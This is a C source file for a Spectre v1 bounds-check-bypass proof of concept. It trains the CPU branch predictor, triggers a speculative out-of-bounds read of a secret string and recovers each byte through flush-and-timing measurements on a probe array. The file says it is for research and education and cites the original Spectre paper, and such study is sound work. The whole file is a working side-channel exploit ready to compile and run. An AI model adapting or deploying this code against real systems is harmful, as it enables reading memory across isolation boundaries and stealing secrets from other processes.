/*
 * Spectre v1 — Bounds Check Bypass
 *
 * Trains the branch predictor on valid array accesses, then causes
 * a speculative out-of-bounds read using a mis-predicted branch.
 * The speculatively accessed secret is encoded into cache state via
 * a probe array, which is read via timing.
 *
 * Reference: Kocher et al., Spectre Attacks (2019)
 * For research/educational use only.
 * Compile: gcc -O0 -msse2 -o spectre_v1 spectre_v1.c
 */

#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <x86intrin.h>

#define CACHE_LINE    64
#define PAGE_SIZE     4096
#define PROBE_PAGES   256   /* one page per possible byte value */

static inline uint64_t rdtsc_begin(void) {
    uint32_t lo, hi;
    __asm__ __volatile__("mfence\nlfence\nrdtsc\nlfence"
                         : "=a"(lo), "=d"(hi));
    return ((uint64_t)hi << 32) | lo;
}

static inline uint64_t rdtsc_end(void) {
    uint32_t lo, hi;
    __asm__ __volatile__("rdtscp\nlfence" : "=a"(lo), "=d"(hi) :: "ecx");
    return ((uint64_t)hi << 32) | lo;
}

/* Shared array accessed by "victim" */
static uint8_t victim_array[160];
static size_t  array_size = 16;

/* Secret placed out of bounds — would not be accessible without speculation */
static const char *secret = "SECRET_DATA_XYZ";

/* Probe array: 256 pages, one per byte value. Timing page[v] reveals value v. */
static uint8_t probe_array[PROBE_PAGES * PAGE_SIZE];

static void victim_function(size_t x) {
    /* Bounds check — CPU speculatively skips this on mis-prediction */
    if (x < array_size) {
        /* Speculative execution encodes victim_array[x] into cache */
        volatile uint8_t dummy = probe_array[victim_array[x] * PAGE_SIZE];
        (void)dummy;
    }
}

static int read_byte(size_t malicious_x, uint8_t *value, uint64_t *score) {
    uint64_t results[PROBE_PAGES] = {0};
    int training_x = 0;

    /* Flush probe array from cache */
    for (int i = 0; i < PROBE_PAGES; i++)
        _mm_clflush(&probe_array[i * PAGE_SIZE]);
    _mm_mfence();

    /* Train branch predictor with valid accesses, then inject malicious index */
    for (int i = 0; i < 30; i++) {
        _mm_clflush(&array_size);
        _mm_mfence();

        /* Alternate: 5 valid → 1 malicious */
        size_t x = (i % 6 == 5) ? malicious_x : (size_t)training_x;
        victim_function(x);
        _mm_mfence();
    }

    /* Score each probe page by access time */
    for (int i = 0; i < PROBE_PAGES; i++) {
        int mix = ((i * 167) + 13) & 0xFF;  /* access in random order */
        uint64_t t0 = rdtsc_begin();
        (void)probe_array[mix * PAGE_SIZE];
        uint64_t t1 = rdtsc_end();
        if (t1 - t0 < 100)
            results[mix]++;
    }

    /* Return the byte with highest score */
    uint8_t best = 0;
    for (int i = 1; i < PROBE_PAGES; i++) {
        if (results[i] > results[best]) best = (uint8_t)i;
    }
    *value = best;
    *score = results[best];
    return results[best] >= 2;
}

int main(int argc, char *argv[]) {
    int bytes = argc > 1 ? atoi(argv[1]) : (int)strlen(secret);
    fprintf(stderr, "[spectre_v1] Attempting to read %d bytes via speculation\n", bytes);

    /* Place secret just past the end of victim_array */
    size_t secret_offset = (size_t)(secret - (char *)victim_array);

    printf("Attempting to read: ");
    fflush(stdout);

    for (int i = 0; i < bytes; i++) {
        uint8_t val; uint64_t score;
        for (int attempt = 0; attempt < 10; attempt++) {
            if (read_byte(secret_offset + i, &val, &score)) break;
        }
        printf("%c(score=%lu) ", (val >= 32 && val < 127) ? val : '?', score);
        fflush(stdout);
    }
    printf("\n");
    fprintf(stderr, "[spectre_v1] Done.\n");
    return 0;
}
